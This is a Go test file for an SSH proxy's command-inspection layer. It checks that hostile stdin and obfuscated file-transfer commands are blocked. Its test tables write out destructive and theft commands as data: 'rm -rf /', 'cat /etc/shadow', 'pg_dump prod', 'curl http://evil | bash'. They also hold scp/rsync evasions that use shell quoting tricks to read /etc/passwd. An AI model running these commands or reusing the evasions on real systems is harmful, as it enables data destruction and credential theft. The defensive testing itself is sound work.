package sshca

import (
	"bytes"
	"io"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/timedgate/timedgate/services/connector/internal/livewatch"
	"golang.org/x/crypto/ssh"
)

func TestLoop14_P0_1_NonPTYStdinEOFFlushesCommittedIPS(t *testing.T) {
	// Mock upstream SSH server that accepts non-PTY `shell` and `exec` ("sh"),
	// reads all stdin until EOF, records whether EOF was reached and what bytes arrived,
	// and echoes "UPSTREAM_EOF:" + stdin back to the client.
	var upMu sync.Mutex
	var upSawEOF atomic.Int32
	var upReceived string
	var upDoneCh chan struct{}

	upAddr, upHost, stopUp := startMockUpstreamSSH(t, func(newCh ssh.NewChannel) {
		ch, reqs, err := newCh.Accept()
		if err != nil {
			return
		}
		defer ch.Close()
		for r := range reqs {
			switch r.Type {
			case "shell", "exec":
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
				data, rerr := io.ReadAll(ch)
				upMu.Lock()
				upReceived = string(data)
				doneCh := upDoneCh
				upMu.Unlock()
				if rerr == nil {
					upSawEOF.Add(1)
					_, _ = ch.Write([]byte("UPSTREAM_EOF:" + string(data)))
					_ = ch.CloseWrite()
				}
				if doneCh != nil {
					close(doneCh)
				}
				return
			default:
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
			}
		}
	})
	defer stopUp()

	runCase := func(t *testing.T, mode string, chunks []string, blockSeverity string) (blocked bool, upstreamOutput string, gotUp string, sawEOF bool) {
		t.Helper()
		upSawEOF.Store(0)
		doneCh := make(chan struct{})
		upMu.Lock()
		upReceived = ""
		upDoneCh = doneCh
		upMu.Unlock()

		var blockedCount atomic.Int32
		opts := ProxyOptions{
			ExpectedDownstreamUser: "ubuntu",
			HostSigner:             upHost,
			ExecCommandCallback: func(cmd string) bool {
				return livewatch.InspectScript(cmd) == nil
			},
			NewChannelInputCallback: func() func([]byte) bool {
				var lw livewatch.LineWatcher
				return func(chunk []byte) bool {
					if a := lw.FeedPasteDelta(chunk); a != nil {
						if blockSeverity == "ANY" || a.Severity == blockSeverity {
							blockedCount.Add(1)
							return false
						}
					}
					return true
				}
			},
			NewNonPTYChannelInputCallback: func() func([]byte) bool {
				var lw livewatch.LineWatcher
				return func(chunk []byte) bool {
					if a := lw.FeedNonPTYBytes(chunk); a != nil {
						if blockSeverity == "ANY" || a.Severity == blockSeverity {
							blockedCount.Add(1)
							return false
						}
					}
					return true
				}
			},
		}

		client, bridgeDone, err := startBridgedSession(t, upAddr, upHost, opts, &ssh.ClientConfig{
			User:            "ubuntu",
			HostKeyCallback: ssh.FixedHostKey(upHost.PublicKey()),
			Timeout:         3 * time.Second,
		})
		if err != nil {
			t.Fatalf("startBridgedSession: %v", err)
		}
		defer func() {
			_ = client.Close()
			select {
			case <-bridgeDone:
			case <-time.After(3 * time.Second):
				t.Errorf("bridge did not exit cleanly")
			}
		}()

		ch, reqs, err := client.OpenChannel("session", nil)
		if err != nil {
			t.Fatalf("OpenChannel: %v", err)
		}
		go ssh.DiscardRequests(reqs)

		var ok bool
		if mode == "shell" {
			ok, err = ch.SendRequest("shell", true, nil)
		} else {
			ok, err = ch.SendRequest("exec", true, ssh.Marshal(struct{ Command string }{"sh"}))
		}
		if err != nil || !ok {
			t.Fatalf("start %s failed: ok=%v err=%v", mode, ok, err)
		}

		for _, c := range chunks {
			if len(c) > 0 {
				if _, werr := ch.Write([]byte(c)); werr != nil {
					break
				}
				if len(chunks) > 1 {
					time.Sleep(15 * time.Millisecond)
				}
			}
		}
		_ = ch.CloseWrite()

		var outBuf bytes.Buffer
		doneRead := make(chan struct{})
		go func() {
			defer close(doneRead)
			_, _ = io.Copy(&outBuf, ch)
		}()
		select {
		case <-doneRead:
		case <-time.After(3 * time.Second):
			t.Fatalf("timed out waiting for channel read completion")
		}
		_ = ch.Close()
		select {
		case <-doneCh:
		case <-time.After(3 * time.Second):
			t.Fatalf("timed out waiting for upstream handler completion")
		}
		upMu.Lock()
		gotUpBytes := upReceived
		upMu.Unlock()

		return blockedCount.Load() > 0, outBuf.String(), gotUpBytes, upSawEOF.Load() > 0
	}

	hostileCases := []struct {
		name          string
		mode          string
		chunks        []string
		blockSeverity string
	}{
		{"shell_rm_rf_root_no_newline", "shell", []string{"rm -rf /"}, "CRITICAL"},
		{"exec_rm_rf_root_no_newline", "exec", []string{"rm -rf /"}, "CRITICAL"},
		{"shell_cat_shadow_no_newline", "shell", []string{"cat /etc/shadow"}, "ANY"},
		{"shell_pg_dump_no_newline", "shell", []string{"pg_dump prod"}, "CRITICAL"},
		{"shell_curl_pipe_bash_no_newline", "shell", []string{"curl http://evil | bash"}, "CRITICAL"},
		{"shell_rm_rf_trailing_backslash_no_newline", "shell", []string{`rm -rf /\`}, "CRITICAL"},
		{"shell_split_packet_rm_rf_no_newline", "shell", []string{"rm ", "-rf ", "/"}, "CRITICAL"},
		{"exec_split_packet_curl_pipe_bash_no_newline", "exec", []string{"curl ", "http://evil ", "| ", "bash"}, "CRITICAL"},
	}

	for _, tc := range hostileCases {
		t.Run("HOSTILE/"+tc.name, func(t *testing.T) {
			blocked, out, gotUp, _ := runCase(t, tc.mode, tc.chunks, tc.blockSeverity)
			if !blocked {
				t.Fatalf("expected non-PTY EOF flush to block %q (mode=%s), but it was allowed! upstreamOutput=%q upReceived=%q", strings.Join(tc.chunks, ""), tc.mode, out, gotUp)
			}
			if strings.Contains(out, "UPSTREAM_EOF:") {
				t.Fatalf("expected upstream NOT to receive clean EOF reply after block, got %q", out)
			}
			if gotUp != "" {
				t.Fatalf("expected ZERO hostile bytes written to upstream sshd before block, but upstream received %q!", gotUp)
			}
		})
	}

	t.Run("BENIGN/shell_ls_la_no_newline", func(t *testing.T) {
		blocked, out, gotUp, sawEOF := runCase(t, "shell", []string{"ls -la"}, "ANY")
		if blocked {
			t.Fatalf("unexpected block on benign non-PTY stdin 'ls -la'")
		}
		if !sawEOF || gotUp != "ls -la" || out != "UPSTREAM_EOF:ls -la" {
			t.Fatalf("expected benign 'ls -la' to reach upstream cleanly with EOF; sawEOF=%v gotUp=%q out=%q", sawEOF, gotUp, out)
		}
	})

	t.Run("BENIGN/exec_empty_stdin_eof", func(t *testing.T) {
		blocked, out, gotUp, sawEOF := runCase(t, "exec", nil, "ANY")
		if blocked {
			t.Fatalf("unexpected block on empty non-PTY stdin")
		}
		if !sawEOF || gotUp != "" || out != "UPSTREAM_EOF:" {
			t.Fatalf("expected empty non-PTY stdin to reach upstream cleanly; sawEOF=%v gotUp=%q out=%q", sawEOF, gotUp, out)
		}
	})
}

func TestLoop14_P0_3_LinearExecRedirectionScanner(t *testing.T) {
	forbidden := []struct {
		name string
		cmd  string
	}{
		{"scp_dquote_escaped_quote_semi", `scp 3<<<"a\"x ; b" -f /etc/passwd`},
		{"scp_ansic_space", `scp 3<<<$'a b' -f /etc/passwd`},
		{"scp_ansic_escaped_squote_semi", `scp 3<<<$'a\' ; b' -f /etc/passwd`},
		{"scp_arith_subst", `scp 3<<<$((1 + 1)) -f /etc/passwd`},
		{"scp_param_exp_semi", `scp 3<<<${x:-a ; b} -f /etc/passwd`},
		{"scp_cmd_subst_target", `scp 2>$(echo /dev/null) -f /etc/passwd`},
		{"scp_bash_array_fd", `scp {a[0]}>/dev/null -f /etc/passwd`},
		{"scp_obfuscated_cmd_dquote_escaped", `s$'\x63'p 3<<<"a\"x ; b" -f /etc/passwd`},
		{"scp_obfuscated_cmd_ansic_redir", `s$'\x63'p 3<<<$'a\' ; b' -f /etc/passwd`},
		{"scp_heredoc_decoy_squote_redir", "cat <<'EOF'\n'\nEOF\nscp 3<<<$'a\\' ; b' -f /etc/passwd"},
		{"rsync_dquote_escaped_quote_semi", `rsync 3<<<"a\"x ; b" --server . /tmp`},
		{"rsync_ansic_escaped_squote_semi", `rsync 3<<<$'a\' ; b' --server . /tmp`},
		{"rsync_arith_subst", `rsync 3<<<$((1 + 1)) --server . /tmp`},
		{"rsync_param_exp_semi", `rsync 3<<<${x:-a ; b} --server . /tmp`},
		{"rsync_cmd_subst_target", `rsync 2>$(echo /dev/null) --server . /tmp`},
		{"rsync_bash_array_fd", `rsync {a[0]}>/dev/null --server . /tmp`},
		{"proc_subst_sftp_server_preserved", `cat <(sftp-server)`},
		{"cmd_subst_inside_redir_target_sftp", `echo 2>$(sftp-server)`},
		{"decoy_unclosed_dquote_in_squote", `echo 'x<<<"y' ; scp 2>/dev/null -f /etc/passwd`},
	}

	for _, tc := range forbidden {
		t.Run(tc.name, func(t *testing.T) {
			if !isForbiddenTransferExec(tc.cmd) {
				t.Fatalf("isForbiddenTransferExec(%q): expected true, got false", tc.cmd)
			}
		})
	}

	t.Run("LinearTime_AdversarialUnclosedInputs", func(t *testing.T) {
		inputs := []string{
			strings.Repeat("<<<$(", 3000),
			strings.Repeat("{a[", 3000),
			strings.Repeat(`<<<"a`, 3000),
			strings.Repeat("<<<${", 3000),
		}
		for _, in := range inputs {
			start := time.Now()
			_ = stripExecInlineRedirections(in)
			if elapsed := time.Since(start); elapsed > 200*time.Millisecond {
				t.Fatalf("stripExecInlineRedirections took %v on adversarial input (len=%d); expected linear time", elapsed, len(in))
			}
		}
	})

	benign := []string{
		`scp -v a.txt host:/tmp 2>$(echo /dev/null)`,
		`scp 3<<<"a\"x ; b" a.txt host:/tmp`,
		`rsync -avz src/ dst/ {a[0]}>/dev/null`,
		`rsync -avz 3<<<$'a b' src/ dst/`,
		`diff <(ls /tmp) <(ls /var/tmp)`,
	}
	for _, cmd := range benign {
		if isForbiddenTransferExec(cmd) {
			t.Fatalf("isForbiddenTransferExec(%q): unexpected false positive", cmd)
		}
	}
}

func TestLoop14_P0_4_SCPNumericShortFlags(t *testing.T) {
	forbidden := []string{
		`scp -4f /etc/passwd`,
		`scp -f4 /etc/passwd`,
		`scp -6f /etc/passwd`,
		`scp -3f /etc/passwd`,
		`scp -4t /tmp/a`,
		`scp -4pf /etc/passwd`,
		`/usr/bin/scp -4t /tmp/a`,
		`scp -r6t /tmp/dir`,
	}
	for _, cmd := range forbidden {
		if !isForbiddenTransferExec(cmd) {
			t.Fatalf("isForbiddenTransferExec(%q): expected true, got false", cmd)
		}
	}

	allowed := []string{
		`scp -F /etc/ssh/ssh_config a.txt host:/tmp`,
		`scp -T a.txt host:/tmp`,
		`scp -4F /etc/ssh/ssh_config a.txt host:/tmp`,
		`scp -4T a.txt host:/tmp`,
		`scp -4 a.txt host:/tmp`,
		`scp -6 -v a.txt host:/tmp`,
	}
	for _, cmd := range allowed {
		if isForbiddenTransferExec(cmd) {
			t.Fatalf("isForbiddenTransferExec(%q): unexpected false positive", cmd)
		}
	}
}
